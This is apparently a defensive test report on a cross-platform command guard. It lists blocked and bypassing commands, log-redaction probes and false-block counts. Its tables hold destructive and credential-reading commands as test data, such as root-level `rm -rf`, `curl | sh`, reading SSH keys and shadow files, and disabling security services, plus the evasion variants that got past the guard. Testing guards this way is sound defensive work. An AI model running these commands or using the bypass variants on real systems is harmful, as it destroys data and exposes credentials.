# Pass 110g — independent verification of the do-not-touch guard

Date: 2026-12-27. Repo `E:\Bubba`, HEAD `35abc4c` (110f). Reviewer: independent verification pass.
Read-only on code and config: nothing in `scripts/` or `config/` was changed. The owner file
`config/computer-scope.json` stayed empty. No destructive command was run.

Method: each guard was built exactly as in `scripts/do_not_touch_test.py` — Windows guard on
the Windows host, Linux and macOS guards with `os_name` passed in and `home=/home/tester` or
/Users/tester`, `cwd=home`, `env={HOME, USER}`. Logging was off (`log=False`).

## Summary

| Check | Result |
| --- | --- |
| 1. The 34 FAIL commands from 110d re-run | **0 still get through** (all block with a rule ID) |
| 2. Sample of previous PASS attempts | **112 re-run, 0 regressions** (Windows 33, Linux 39, macOS 40) |
| 3. Fresh adversarial round | **83 attempts: 16 unblocked** (1 is the by-design read-only raw-device allow; **15 harmful holes**) |
| 3b. Follow-up neighbour probes | 17 probes: **13 more harmful commands pass** -> **28 distinct failing commands, 4 root causes** |
| 4. Safe commands | **147 tested (Windows 49, Linux 48, macOS 50): 49 false blocks** |
| Log redaction fresh probes | 8 tested, **4 leaks** |
| Owner folder and unknown-OS fail-closed | Owner folder works; unknown OS fails closed on all 20 probes. Minor: command block from an owner folder reports source `default` instead of `owner` |

Counts requested: **0 of 34 still get through; 0 regressions; 28 new hole commands (4 root causes); 49 false blocks.**

## Table 1 — the 34 FAIL commands from 110d re-run on current code

All 34 block with a rule ID. No FAIL row still gets through.

| OS | 110d # | Command | Decision | Rule | Result |
| --- | --- | --- | --- | --- | --- |
| windows | 27 | `taskkill /f /pid 500` | BLOCK | SHP-KILL-SYS | PASS |
| windows | 40 | `Stop-Process -Name lsass` | BLOCK | SHP-KILL-SYS | PASS |
| windows | 41 | `cmd /c C:\Temp\cleanup.bat` | BLOCK | SHP-SHELL-HIDE | PASS |
| windows | 42 | `C:\Temp\cleanup.bat` | BLOCK | SHP-SHELL-HIDE | PASS |
| windows | 57 | `copy x \\.\PhysicalDrive0` | BLOCK | DEF-GLOBALROOT | PASS |
| windows | 58 | `echo x > \\.\PhysicalDrive0` | BLOCK | DEF-GLOBALROOT | PASS |
| windows | 59 | `echo x > \\.\HarddiskVolume3` | BLOCK | DEF-GLOBALROOT | PASS |
| windows | 60 | `taskkill /f /im lsass` | BLOCK | SHP-KILL-SYS | PASS |
| windows | 61 | `Stop-Process -Name lsass` | BLOCK | SHP-KILL-SYS | PASS |
| windows | 62 | `Stop-Process -Id 500` | BLOCK | SHP-KILL-SYS | PASS |
| windows | 67 | `del C:\Program Files\App\x.txt` | BLOCK | DEF-PROGFILES | PASS |
| linux | 3 | `rm -fr /` | BLOCK | SHR-02 | PASS |
| linux | 4 | `rm -r -f /` | BLOCK | SHR-02 | PASS |
| linux | 5 | `rm -r -f --no-preserve-root /` | BLOCK | SHR-02 | PASS |
| linux | 9 | `cd /; rm -rf *` | BLOCK | SHR-02 | PASS |
| linux | 11 | `cd /et? && rm -rf *` | BLOCK | SHR-02 | PASS |
| linux | 14 | `rm -rf /et*/*` | BLOCK | SHR-02 | PASS |
| linux | 18 | `D=/etc; rm -rf "$D"` | BLOCK | SHR-02 | PASS |
| linux | 20 | `rm -rf ~/../..` | BLOCK | SHR-02 | PASS |
| linux | 33 | `sh /tmp/evil.sh` | BLOCK | DEF-EVASION | PASS |
| linux | 36 | `tar -C ~ -czf /tmp/k.tgz .ssh` | BLOCK | L-21 | PASS |
| linux | 71 | `echo cm0gLXJmIC9ldGM= \| base64 -d \| sh` | BLOCK | DEF-EVASION | PASS |
| linux | 72 | `echo 'rm -rf /etc' > /tmp/x.sh; sh /tmp/x.sh` | BLOCK | DEF-EVASION | PASS |
| linux | 82 | `rm -rf /et*/` | BLOCK | SHR-02 | PASS |
| linux | 83 | `rm -rf /var/l?g` | BLOCK | L-61 | PASS |
| linux | 86 | `cd / ; rm -rf *` | BLOCK | SHR-02 | PASS |
| linux | 87 | `X=/etc; rm -rf $X` | BLOCK | SHR-02 | PASS |
| macos | 1 | `rm -fr /` | BLOCK | SHR-02 | PASS |
| macos | 2 | `rm -r -f /` | BLOCK | SHR-02 | PASS |
| macos | 3 | `rm -rf ~/../..` | BLOCK | SHR-02 | PASS |
| macos | 4 | `cd /; rm -rf *` | BLOCK | SHR-02 | PASS |
| macos | 5 | `cd /et?; rm -rf *` | BLOCK | SHR-02 | PASS |
| macos | 43 | `/bin/rm -fr /` | BLOCK | SHR-02 | PASS |
| macos | 46 | `D=/System; rm -rf "$D"` | BLOCK | SHR-02 | PASS |

## Table 2 — sample of 112 previous PASS attempts (at least 60 required)

Sample chosen across all three OS lists: Windows 33, Linux 39, macOS 40. For rows that were
expected to block/warn, PASS means still blocked/warned with a rule ID. For rows that were
deliberately allowed before (safe commands), PASS means still allowed. **0 regressions.**

### Windows — 33 sampled, 0 regressions

| # | Attempt | Expected | Decision | Rule | Result |
| --- | --- | --- | --- | --- | --- |
| 1 | `del /s /q C:\Windows\System32` | block | BLOCK | DEF-SYS32 | PASS |
| 2 | `rd /s /q C:\Windows` | block | BLOCK | DEF-WIN | PASS |
| 3 | `cmd /c del C:\Windows\System32\kernel32.dll` | block | BLOCK | DEF-SYS32 | PASS |
| 4 | `powershell -Command "Remove-Item -Recurse -Force C:\Windows\System32"` | block | BLOCK | DEF-SYS32 | PASS |
| 5 | `del C:\Windows\System32\kernel32.dll` | block | BLOCK | DEF-SYS32 | PASS |
| 6 | `del /s /q C:\WINDOWS\SYSTEM32` | block | BLOCK | DEF-SYS32 | PASS |
| 7 | `del C:\Windows\System32\..\..\Windows\System32\drivers\foo.sys` | block | BLOCK | DEF-DRIVERS | PASS |
| 8 | `format C:` | block | BLOCK | SHP-DISK-FORMAT | PASS |
| 9 | `diskpart` | block | BLOCK | SHP-DISK-FORMAT | PASS |
| 10 | `vssadmin delete shadows /all` | block | BLOCK | SHP-DISK-WIPE | PASS |
| 11 | `shutdown /s /t 0` | block | BLOCK | SHP-POWER | PASS |
| 12 | `reg delete HKLM\SAM /f` | block | BLOCK | SHP-REG-DEL | PASS |
| 13 | `reg add HKLM\Software\X /v Y /d Z` | block | BLOCK | SHP-REG-WRITE | PASS |
| 14 | `sc stop WinDefend` | block | BLOCK | SHP-SVC-STOP | PASS |
| 15 | `Stop-Service WinDefend` | block | BLOCK | SHP-SVC-STOP | PASS |
| 16 | `takeown /f C:\Windows\System32 /r` | block | BLOCK | SHP-OWN | PASS |
| 17 | `icacls C:\Windows\System32 /grant Everyone:F /t` | block | BLOCK | SHP-OWN | PASS |
| 18 | `bcdedit /set {default} recoveryenabled No` | block | BLOCK | SHP-BOOT | PASS |
| 19 | `netsh advfirewall set allprofiles state off` | block | BLOCK | SHP-SEC-OFF | PASS |
| 20 | `wevtutil cl System` | block | BLOCK | SHP-LOG-CLR | PASS |
| 21 | `taskkill /f /im lsass.exe` | block | BLOCK | SHP-KILL-SYS | PASS |
| 22 | `powershell -EncodedCommand SQBFAFgA` | block | BLOCK | SHP-SHELL-HIDE | PASS |
| 23 | `powershell -File C:\temp\x.ps1` | block | BLOCK | SHP-SHELL-HIDE | PASS |
| 24 | `del C:\Users\Alice\Documents\report.docx` | block | BLOCK | DEF-USER-DATA | PASS |
| 25 | `del C:\Users\Alice\AppData\Local\x.txt` | block | BLOCK | DEF-APPDATA | PASS |
| 26 | `del "C:\Windows\System32\config\SAM"` | block | BLOCK | DEF-HIVES | PASS |
| 27 | `del C:\Wi*\System32\kernel32.dll` | block | BLOCK | SHP-DEL-WILD | PASS |
| 28 | `echo x & del C:\Windows\System32\kernel32.dll` | block | BLOCK | DEF-SYS32 | PASS |
| 29 | `wmic logicaldisk get name` | allow | ALLOW | - | PASS |
| 30 | `C:\Windows\System32\config\SAM` | block | BLOCK | DEF-HIVES | PASS |
| 31 | `C:\Users\Alice\Desktop\x.txt` | block | BLOCK | DEF-USER-DATA | PASS |
| 32 | `C:\Users\Alice\project\main.py` | allow | ALLOW | - | PASS |
| 33 | `del C:\Users\Alice\proj\tmp.txt` | allow | ALLOW | - | PASS |

### Linux — 39 sampled, 0 regressions

| # | Attempt | Expected | Decision | Rule | Result |
| --- | --- | --- | --- | --- | --- |
| 1 | `rm -rf /` | block | BLOCK | SHR-02 | PASS |
| 2 | `rm -rf /*` | block | BLOCK | SHR-02 | PASS |
| 3 | `rm -rf --no-preserve-root /` | block | BLOCK | SHR-02 | PASS |
| 4 | `rm -rf -- /` | block | BLOCK | SHR-02 | PASS |
| 5 | `cd / && rm -rf *` | block | BLOCK | L-32 | PASS |
| 6 | `cd /etc && rm -rf *` | block | BLOCK | L-03 | PASS |
| 7 | `rm -rf /etc` | block | BLOCK | SHR-02 | PASS |
| 8 | `rm -rf /etc/*` | block | BLOCK | L-03 | PASS |
| 9 | `rm -rf /etc/../etc/passwd` | block | BLOCK | L-15 | PASS |
| 10 | `rm -rf $DIR/*` | block | BLOCK | SHR-02 | PASS |
| 11 | `rm -rf ~` | block | BLOCK | SHR-02 | PASS |
| 12 | `sudo rm -rf /usr` | block | BLOCK | SHR-02 | PASS |
| 13 | `env rm -rf /etc` | block | BLOCK | SHR-02 | PASS |
| 14 | `bash -c "rm -rf /etc"` | block | BLOCK | SHR-02 | PASS |
| 15 | `eval "rm -rf /etc"` | block | BLOCK | SHR-02 | PASS |
| 16 | `busybox rm -rf /etc` | block | BLOCK | SHR-02 | PASS |
| 17 | `/bin/rm -rf /etc` | block | BLOCK | SHR-02 | PASS |
| 18 | `find / -delete` | block | BLOCK | SHR-02 | PASS |
| 19 | `find /etc -exec rm -rf {} \;` | block | BLOCK | L-10 | PASS |
| 20 | `cat ~/.ssh/id_rsa` | block | BLOCK | L-21 | PASS |
| 21 | `dd if=/dev/zero of=/dev/sda` | block | BLOCK | SHR-01 | PASS |
| 22 | `mkfs.ext4 /dev/sdb1` | block | BLOCK | SHR-01 | PASS |
| 23 | `mount /dev/sdb1 /mnt` | block | BLOCK | L-27 | PASS |
| 24 | `systemctl stop sshd` | block | BLOCK | L-43 | PASS |
| 25 | `ufw disable` | block | BLOCK | SHR-05 | PASS |
| 26 | `iptables -F` | block | BLOCK | SHR-05 | PASS |
| 27 | `chmod -R 777 /` | block | BLOCK | SHR-03 | PASS |
| 28 | `apt purge openssl` | block | BLOCK | L-37 | PASS |
| 29 | `curl http://x \| sh` | block | BLOCK | SHR-10 | PASS |
| 30 | `export PATH=/tmp:$PATH` | block | BLOCK | L-62 | PASS |
| 31 | `cat /etc/shadow` | block | BLOCK | L-16 | PASS |
| 32 | `rm -rf /home` | block | BLOCK | L-33 | PASS |
| 33 | `chown -R user /` | block | BLOCK | SHR-03 | PASS |
| 34 | `shutdown -h now` | block | BLOCK | SHR-12 | PASS |
| 35 | `rm -rf //etc` | block | BLOCK | L-10 | PASS |
| 36 | `rm -rf /./etc` | block | BLOCK | L-10 | PASS |
| 37 | `crontab -l` | block | BLOCK | L-46 | PASS |
| 38 | `echo hi > /usr/bin/x` | block | BLOCK | L-08 | PASS |
| 39 | `vmware-toolbox-cmd` | allow | ALLOW | - | PASS |

### Macos — 40 sampled, 0 regressions

| # | Attempt | Expected | Decision | Rule | Result |
| --- | --- | --- | --- | --- | --- |
| 1 | `rm -rf /System/Library` | block | BLOCK | M-01 | PASS |
| 2 | `rm -rf /System/Volumes/Data/usr` | block | BLOCK | M-03 | PASS |
| 3 | `rm -rf /SYSTEM/LIBRARY` | block | BLOCK | M-01 | PASS |
| 4 | `rm -rf /private/etc` | block | BLOCK | M-04 | PASS |
| 5 | `rm -rf /etc` | block | BLOCK | SHR-02 | PASS |
| 6 | `rm -rf /tmp/x` | block | BLOCK | M-05 | PASS |
| 7 | `rm -rf /Users` | block | BLOCK | M-46 | PASS |
| 8 | `rm -rf /Applications` | block | BLOCK | SHR-02 | PASS |
| 9 | `diskutil eraseDisk APFS x disk2` | block | BLOCK | SHR-01 | PASS |
| 10 | `diskutil apfs deleteVolume disk3` | block | BLOCK | M-33 | PASS |
| 11 | `csrutil disable` | block | BLOCK | M-10 | PASS |
| 12 | `fdesetup disable` | block | BLOCK | M-36 | PASS |
| 13 | `nvram -d boot-args` | block | BLOCK | SHR-12 | PASS |
| 14 | `tmutil disable` | block | BLOCK | M-29 | PASS |
| 15 | `spctl --master-disable` | block | BLOCK | M-38 | PASS |
| 16 | `xattr -d com.apple.quarantine /Applications/x.app` | block | BLOCK | M-41 | PASS |
| 17 | `defaults write com.apple.finder X Y` | block | BLOCK | M-16 | PASS |
| 18 | `pmset -a sleep 0` | block | BLOCK | M-17 | PASS |
| 19 | `killall -9 WindowServer` | block | BLOCK | M-15 | PASS |
| 20 | `osascript -e 'tell application "System Events" to shut down'` | block | BLOCK | M-18 | PASS |
| 21 | `brew uninstall x` | block | BLOCK | M-42 | PASS |
| 22 | `mount -uw /` | block | BLOCK | M-02 | PASS |
| 23 | `launchctl bootout system/x` | block | BLOCK | SHR-04 | PASS |
| 24 | `socketfilterfw --setglobalstate off` | block | BLOCK | SHR-05 | PASS |
| 25 | `security dump-keychain` | block | BLOCK | SHR-09 | PASS |
| 26 | `cat ~/Library/Keychains/login.keychain-db` | block | BLOCK | M-26 | PASS |
| 27 | `cat ~/.aws/credentials` | block | BLOCK | M-27 | PASS |
| 28 | `sudo rm -rf /` | block | BLOCK | SHR-02 | PASS |
| 29 | `bash -c 'rm -rf /Library'` | block | BLOCK | SHR-02 | PASS |
| 30 | `sh -c 'rm -rf /'` | block | BLOCK | SHR-02 | PASS |
| 31 | `find / -delete` | block | BLOCK | SHR-02 | PASS |
| 32 | `echo x > /etc/hosts` | block | BLOCK | M-04 | PASS |
| 33 | `sh /tmp/e.sh` | block | BLOCK | M-05 | PASS |
| 34 | `rm -rf /opt/homebrew` | block | BLOCK | M-42 | PASS |
| 35 | `ls /Applications` | block | WARN | M-08 | PASS |
| 36 | `defaults read com.apple.finder` | allow | ALLOW | - | PASS |
| 37 | `security list-keychains` | allow | ALLOW | - | PASS |
| 38 | `brew list` | allow | ALLOW | - | PASS |
| 39 | `pmset -g` | allow | ALLOW | - | PASS |
| 40 | `/usr/bin/git status` | allow | ALLOW | - | PASS |

## Table 3 — fresh adversarial attempts aimed at the new code

83 fresh attempts in the main round (Linux 56, macOS 6, Windows 21). All 83 are listed.
`HOLE` means the command was allowed when it can destroy data or run an unchecked script.
`type \\.\PhysicalDrive0` is ALLOW by design (110e: read-only raw-device actions are allowed),
so it is marked POLICY, not counted as a bypass hole.

| OS | Attempt | Decision | Rule | Verdict |
| --- | --- | --- | --- | --- |
| linux | `rm -f /` | BLOCK | SHR-02 | PASS |
| linux | `rm -r /` | BLOCK | SHR-02 | PASS |
| linux | `rm --recursive /` | BLOCK | SHR-02 | PASS |
| linux | `rm --force /` | BLOCK | SHR-02 | PASS |
| linux | `rm -rf --no-preserve-root /etc` | BLOCK | SHR-02 | PASS |
| linux | `rm -rf /etc//` | BLOCK | L-10 | PASS |
| linux | `rm -rf /etc/.` | BLOCK | L-10 | PASS |
| linux | `rm -rf /etc/..` | BLOCK | SHR-02 | PASS |
| linux | `rm -rf /..` | BLOCK | SHR-02 | PASS |
| linux | `rm -rf /./` | BLOCK | SHR-02 | PASS |
| linux | `cd /tmp; cd /; rm -rf *` | BLOCK | SHR-02 | PASS |
| linux | `cd /etc; rm -rf passwd` | BLOCK | L-15 | PASS |
| linux | `cd /; rm -rf etc` | BLOCK | SHR-02 | PASS |
| linux | `cd ~/../..; rm -rf *` | BLOCK | SHR-02 | PASS |
| linux | `cd -P /; rm -rf *` | BLOCK | L-21 | PASS |
| linux | `cd -- /; rm -rf *` | BLOCK | L-21 | PASS |
| linux | `pushd /; rm -rf *` | BLOCK | L-21 | PASS |
| linux | `D=/; rm -rf "$D"` | BLOCK | SHR-02 | PASS |
| linux | `D=/etc; E="$D"; rm -rf "$E"` | BLOCK | SHR-02 | PASS |
| linux | `export D=/etc; rm -rf $D` | BLOCK | SHR-02 | PASS |
| linux | `D=/etc; rm -rf ${D}` | BLOCK | SHR-02 | PASS |
| linux | `DIR=/etc; cd $DIR; rm -rf passwd` | BLOCK | L-15 | PASS |
| linux | `rm -rf /e*` | BLOCK | SHR-02 | PASS |
| linux | `rm -rf /[e]tc` | BLOCK | SHR-02 | PASS |
| linux | `rm -rf /{etc,usr}` | BLOCK | SHR-02 | PASS |
| linux | `rm -rf /var/{log,lib}` | ALLOW | - | **CLOSED in 110h** |
| linux | `rm -rf ~/.*` | BLOCK | L-33 | PASS |
| linux | `rm -rf /home/tester/.*` | BLOCK | L-33 | PASS |
| linux | `rm -rf ~/../../../etc` | BLOCK | L-10 | PASS |
| linux | `rm -rf /boot/*` | BLOCK | L-01 | PASS |
| linux | `rm -rf /var/lo[g]` | BLOCK | L-61 | PASS |
| linux | `rm -rf /etc/./../etc` | BLOCK | L-10 | PASS |
| linux | `rm -rf $HOME_ROOT` | BLOCK | DEF-EVASION | PASS |
| linux | `rm -rf ~root` | WARN | L-50 | PASS |
| linux | `rm -rf ""` | WARN | L-50 | PASS |
| linux | `rm -- -rf /` | BLOCK | SHR-02 | PASS |
| linux | `rm -rf -- /` | BLOCK | SHR-02 | PASS |
| linux | `busybox sh /tmp/e.sh` | ALLOW | - | **CLOSED in 110h** |
| linux | `env sh /tmp/e.sh` | ALLOW | - | **CLOSED in 110h** |
| linux | `sudo sh /tmp/e.sh` | ALLOW | - | **CLOSED in 110h** |
| linux | `nohup sh /tmp/e.sh` | ALLOW | - | **CLOSED in 110h** |
| linux | `. /tmp/x.sh` | ALLOW | - | **CLOSED in 110h** |
| linux | `source /tmp/x.sh` | ALLOW | - | **CLOSED in 110h** |
| linux | `bash < /tmp/x.sh` | BLOCK | DEF-EVASION | PASS |
| linux | `sh -s < /tmp/x.sh` | BLOCK | DEF-EVASION | PASS |
| linux | `printf 'rm -rf /etc' \| bash` | BLOCK | DEF-EVASION | PASS |
| linux | `base64 -d /tmp/x.b64 \| sh` | BLOCK | DEF-EVASION | PASS |
| linux | `sh -c "rm -rf /etc"` | BLOCK | SHR-02 | PASS |
| linux | `tar -C /home/tester -czf /tmp/k.tgz .gnupg` | BLOCK | L-22 | PASS |
| linux | `cd ~; tar -czf /tmp/k.tgz .ssh` | BLOCK | L-21 | PASS |
| linux | `git -C /etc status` | BLOCK | L-10 | PASS |
| linux | `echo 'rm -rf /' > /tmp/x.sh; bash /tmp/x.sh` | BLOCK | DEF-EVASION | PASS |
| linux | `python3 -c "import os; os.remove('/etc/passwd')"` | BLOCK | L-15 | PASS |
| linux | `perl -e 'unlink "/etc/shadow"'` | BLOCK | L-16 | PASS |
| linux | `find / -maxdepth 1 -delete` | BLOCK | SHR-02 | PASS |
| linux | `find /etc -exec rm -rf {} +` | BLOCK | L-10 | PASS |
| macos | `cd -P /; rm -rf *` | WARN | M-20 | PASS |
| macos | `RM=/; rm -rf $RM` | BLOCK | SHR-02 | PASS |
| macos | `rm -rf /System/Library/{CoreServices,Extensions}` | BLOCK | M-01 | PASS |
| macos | `env sh /tmp/e.sh` | BLOCK | M-05 | PASS |
| macos | `bash < /tmp/x.sh` | BLOCK | M-05 | PASS |
| macos | `source /tmp/x.sh` | BLOCK | M-05 | PASS |
| windows | `Get-ChildItem C:\Program Files` | BLOCK | DEF-PROGFILES | PASS |
| windows | `dir C:\Program Files` | BLOCK | DEF-PROGFILES | PASS |
| windows | `del C:\Program Files (x86)\App\x.txt` | BLOCK | DEF-PROGFILES | PASS |
| windows | `del C:\Users\Alice\Documents\My Report.docx` | BLOCK | DEF-USER-DATA | PASS |
| windows | `del "C:\Program Files\App\x.txt"` | BLOCK | DEF-PROGFILES | PASS |
| windows | `del C:\Program	Files\App\x.txt` | BLOCK | DEF-PROGFILES | PASS |
| windows | `del C:\Progra~1\App\x.txt` | BLOCK | DEF-PROGFILES | PASS |
| windows | `type \\.\PhysicalDrive0` | ALLOW | - | POLICY (read-only allow) |
| windows | `copy x \\.\CdRom0` | BLOCK | DEF-GLOBALROOT | PASS |
| windows | `echo x > \\.\C:` | BLOCK | DEF-EVASION | PASS |
| windows | `wscript C:\Temp\x.vbs` | ALLOW | - | **CLOSED in 110h** |
| windows | `cscript C:\Temp\x.js` | ALLOW | - | **CLOSED in 110h** |
| windows | `mshta C:\Temp\x.hta` | ALLOW | - | **CLOSED in 110h** |
| windows | `rundll32 C:\Temp\x.dll,Run` | ALLOW | - | **CLOSED in 110h** |
| windows | `cmd /c start C:\Temp\cleanup.bat` | BLOCK | SHP-SHELL-HIDE | PASS |
| windows | `taskkill /f /im lsass*` | ALLOW | - | **CLOSED in 110h** |
| windows | `Stop-Process -Name lsass*` | ALLOW | - | **CLOSED in 110h** |
| windows | `Stop-Process 500` | ALLOW | - | **CLOSED in 110h** |
| windows | `taskkill /PID 500 /F` | BLOCK | SHP-KILL-SYS | PASS |
| windows | `taskkill /f /im LSASS.EXE` | BLOCK | SHP-KILL-SYS | PASS |
| windows | `kill -9 500` | ALLOW | - | **CLOSED in 110h** |

### Follow-up neighbour probes

| OS | Attempt | Decision | Rule | Verdict |
| --- | --- | --- | --- | --- |
| linux | `env sh /data/evil.sh` | ALLOW | - | **CLOSED in 110h** |
| linux | `busybox sh /data/evil.sh` | ALLOW | - | **CLOSED in 110h** |
| linux | `source /data/x.sh` | ALLOW | - | **CLOSED in 110h** |
| linux | `. /data/x.sh` | ALLOW | - | **CLOSED in 110h** |
| linux | `rm -rf /var/{cache,lib}` | ALLOW | - | **CLOSED in 110h** |
| linux | `rm -rf /home/{tester,other}` | WARN | L-50 | PASS (blocked) |
| macos | `env sh /data/evil.sh` | ALLOW | - | **CLOSED in 110h** |
| macos | `busybox sh /data/evil.sh` | ALLOW | - | **CLOSED in 110h** |
| macos | `sudo sh /data/evil.sh` | ALLOW | - | **CLOSED in 110h** |
| macos | `source /data/x.sh` | ALLOW | - | **CLOSED in 110h** |
| macos | `rm -rf /var/{log,lib}` | BLOCK | M-04 | PASS |
| windows | `kill 500` | ALLOW | - | **CLOSED in 110h** |
| windows | `kill -9 lsass` | ALLOW | - | **CLOSED in 110h** |
| windows | `taskkill /F /IM lsass*` | ALLOW | - | **CLOSED in 110h** (case variant of row above) |
| windows | `Stop-Process -Name 'lsass'` | BLOCK | SHP-KILL-SYS | PASS |
| windows | `cmd /c wscript C:\Temp\x.vbs` | ALLOW | - | **CLOSED in 110h** |
| windows | `powershell -Command wscript C:\Temp\x.vbs` | ALLOW | - | **CLOSED in 110h** |

### Owner folder rules, unknown OS, log redaction

Owner folder checks (custom owner files, defaults untouched):

| OS | Input | Decision | Rule | Source | Note |
| --- | --- | --- | --- | --- | --- |
| windows | `C:\Data\SecretFolder\f.txt` | BLOCK | OWNER-FOLDER-1 | owner |  |
| windows | `C:\Data\secretfolder\f.txt` | BLOCK | OWNER-FOLDER-1 | owner |  |
| windows | `C:\Data\SecretFolder2\f.txt` | ALLOW | - | default | correctly not owner-matched; Linux still WARNs L-50 on /home |
| windows | `del C:\Data\SecretFolder\f.txt` | BLOCK | OWNER-FOLDER-1 | default | CLOSED in 110h: command source now reports owner |
| windows | `dir C:\Data\SecretFolder` | BLOCK | OWNER-FOLDER-1 | default | CLOSED in 110h: command source now reports owner |
| windows | `C:\Data\My Custom Folder\x.txt` | BLOCK | OWNER-FOLDER-1 | owner |  |
| windows | `del C:\Data\My Custom Folder\x.txt` | BLOCK | OWNER-FOLDER-1 | default | CLOSED in 110h: command source now reports owner |
| windows | `D:\Data\Custom\f.txt` | ALLOW | - | default | D: is not a fixed drive on this PC; rule applies to fixed drives only |
| linux | `/home/tester/Data/SecretFolder/f.txt` | BLOCK | OWNER-FOLDER-1 | owner |  |
| linux | `/home/tester/Data/SecretFolder2/f.txt` | BLOCK | L-50 | default | correctly not owner-matched; Linux still WARNs L-50 on /home |
| linux | `ls /home/tester/Data/SecretFolder` | BLOCK | OWNER-FOLDER-1 | owner |  |

Unknown OS fail-closed: tested `plan9`, `freebsd`, `solaris`, `android`; 20 probes
(path `/tmp/...`, path `/etc/shadow`, command `echo hi`, command `ls /tmp/...`,
command `rm -rf /etc`). All 4 names resolved to `unsupported`; every probe blocked
(`DEF-APP` for unresolved paths/commands, `SHR-02` for `rm -rf /etc`). **0 open.**

Log redaction fresh probes:

| Input | Redacted output | Leak? |
| --- | --- | --- |
| `Authorization: Basic dXNlcjpwYXNz` | `Authorization: <redacted> dXNlcjpwYXNz` | **CLOSED in 110h** |
| `curl -H 'Authorization: Basic dXNlcjpwYXNz' http://x` | `curl -H 'Authorization: <redacted> dXNlcjpwYXNz' http://x` | **CLOSED in 110h** |
| `mysql -u root -p Secret123` | `mysql -u root -p Secret123` | **CLOSED in 110h** |
| `setx API_SECRET abc123` | `setx API_SECRET abc123` | **CLOSED in 110h** |
| `curl --api-key abc123def http://x` | `curl --api-key <redacted> http://x` | ok |
| `git clone https://user:tok123@github.com/x/y` | `git clone https://<redacted>@github.com/x/y` | ok |
| `--password=hunter2` | `--password=<redacted>` | ok |
| `PASSWORD = hunter2` | `PASSWORD=<redacted>` | ok |

## Table 4 — ordinary safe commands (at least 40 per OS)

False blocks: **Windows 2 of 49, Linux 24 of 48, macOS 23 of 50 = 49 total.**
Every false block and its rule is listed below. On Windows the app own process was
injected as `app_pids=[4321]` for the two kill commands.

### Windows — 49 commands, 2 false blocks

| Command | Decision | Rule | False block? |
| --- | --- | --- | --- |
| `dir E:\Bubba` | ALLOW | - | no |
| `dir /b E:\Bubba\scripts` | ALLOW | - | no |
| `Get-ChildItem E:\Bubba` | ALLOW | - | no |
| `ls E:\Bubba` | ALLOW | - | no |
| `type E:\Bubba\README.md` | ALLOW | - | no |
| `Get-Content E:\Bubba\README.md` | ALLOW | - | no |
| `type E:\Bubba\website\index.html` | ALLOW | - | no |
| `git status` | ALLOW | - | no |
| `git diff` | ALLOW | - | no |
| `git log --oneline -5` | ALLOW | - | no |
| `git add .` | ALLOW | - | no |
| `git commit -m "fix typo"` | ALLOW | - | no |
| `git clean -n` | ALLOW | - | no |
| `git clean -nd` | ALLOW | - | no |
| `git checkout -- README.md` | ALLOW | - | no |
| `python -m pytest` | ALLOW | - | no |
| `python -m unittest` | ALLOW | - | no |
| `npm test` | ALLOW | - | no |
| `npm install` | ALLOW | - | no |
| `pip install requests` | ALLOW | - | no |
| `python -m pip install --upgrade pip` | ALLOW | - | no |
| `npm install --save-dev jest` | ALLOW | - | no |
| `node --version` | ALLOW | - | no |
| `python --version` | ALLOW | - | no |
| `mkdir E:\Bubba\tmp\build` | ALLOW | - | no |
| `echo hi > E:\Bubba\tmp\notes.txt` | ALLOW | - | no |
| `del E:\Bubba\tmp\scratch.tmp` | ALLOW | - | no |
| `Remove-Item E:\Bubba\tmp\scratch.tmp` | ALLOW | - | no |
| `copy E:\Bubba\tmp\a.txt E:\Bubba\tmp\b.txt` | ALLOW | - | no |
| `move E:\Bubba\tmp\a.txt E:\Bubba\tmp\b.txt` | ALLOW | - | no |
| `ren E:\Bubba\tmp\a.txt b.txt` | ALLOW | - | no |
| `echo hello` | ALLOW | - | no |
| `echo x > E:\Bubba\tmp\out.txt` | ALLOW | - | no |
| `type E:\Bubba\logs\app.log` | ALLOW | - | no |
| `Get-Content E:\Bubba\logs\app.log -Tail 50` | ALLOW | - | no |
| `copy README.md E:\Bubba\tmp\README.bak` | ALLOW | - | no |
| `robocopy E:\Bubba\tmp E:\Bubba\tmp2 /e` | ALLOW | - | no |
| `python -m pytest tests/` | ALLOW | - | no |
| `python -m http.server 8000` | ALLOW | - | no |
| `curl -I http://127.0.0.1:8000/` | ALLOW | - | no |
| `git stash list` | ALLOW | - | no |
| `git branch` | ALLOW | - | no |
| `git show --stat HEAD` | ALLOW | - | no |
| `pip list` | ALLOW | - | no |
| `npm ls` | ALLOW | - | no |
| `python -m compileall scripts` | ALLOW | - | no |
| `findstr todo E:\Bubba\README.md` | ALLOW | - | no |
| `taskkill /pid 4321 /f` | BLOCK | SHP-KILL-SYS | **YES (BLOCK-ALL)** — cleared in 110h |
| `Stop-Process -Id 4321` | BLOCK | SHP-KILL-SYS | **YES (BLOCK-ALL)** — cleared in 110h |

### Linux — 48 commands, 24 false blocks

| Command | Decision | Rule | False block? |
| --- | --- | --- | --- |
| `ls /home/tester/proj` | WARN | L-50 | **YES (WARN)** — cleared in 110i |
| `ls -la /home/tester/proj` | WARN | L-50 | **YES (WARN)** — cleared in 110i |
| `ls /data/work` | ALLOW | - | no |
| `cat /home/tester/proj/main.py` | WARN | L-50 | **YES (WARN)** — cleared in 110i |
| `head -n 20 /home/tester/proj/main.py` | WARN | L-50 | **YES (WARN)** — cleared in 110i |
| `tail -n 50 /home/tester/proj/app.log` | WARN | L-50 | **YES (WARN)** — cleared in 110i |
| `cat /home/tester/proj/app.log` | WARN | L-50 | **YES (WARN)** — cleared in 110i |
| `grep -n def /home/tester/proj/main.py` | WARN | L-50 | **YES (WARN)** — cleared in 110i |
| `less /home/tester/proj/app.log` | WARN | L-50 | **YES (WARN)** — cleared in 110i |
| `wc -l /home/tester/proj/main.py` | WARN | L-50 | **YES (WARN)** — cleared in 110i |
| `stat /home/tester/proj/main.py` | WARN | L-50 | **YES (WARN)** — cleared in 110i |
| `du -sh /home/tester/proj` | WARN | L-50 | **YES (WARN)** — cleared in 110i |
| `find /home/tester/proj -name '*.py'` | WARN | L-50 | **YES (WARN)** — cleared in 110i |
| `cd /home/tester/proj && git status` | WARN | L-50 | **YES (WARN)** — cleared in 110i |
| `git status` | ALLOW | - | no |
| `git diff` | ALLOW | - | no |
| `git log --oneline -5` | ALLOW | - | no |
| `git add .` | ALLOW | - | no |
| `git commit -m "fix typo"` | ALLOW | - | no |
| `git clean -n` | ALLOW | - | no |
| `git clean -nd` | ALLOW | - | no |
| `git -C /home/tester/proj status` | WARN | L-50 | **YES (WARN)** — cleared in 110i |
